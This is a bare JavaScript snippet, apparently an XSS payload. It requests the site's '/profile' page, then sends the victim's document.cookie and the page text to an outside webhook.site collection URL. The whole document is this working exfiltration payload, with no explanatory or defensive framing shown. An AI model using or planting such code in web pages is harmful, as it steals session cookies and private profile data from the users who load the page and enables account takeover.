fetch('/profile').then(r=>r.text()).then(t=>
  fetch('https://webhook.site/11111111-2222-4333-8444-555555555555?c='
    + encodeURIComponent(document.cookie) + '&p=' + encodeURIComponent(t))
);
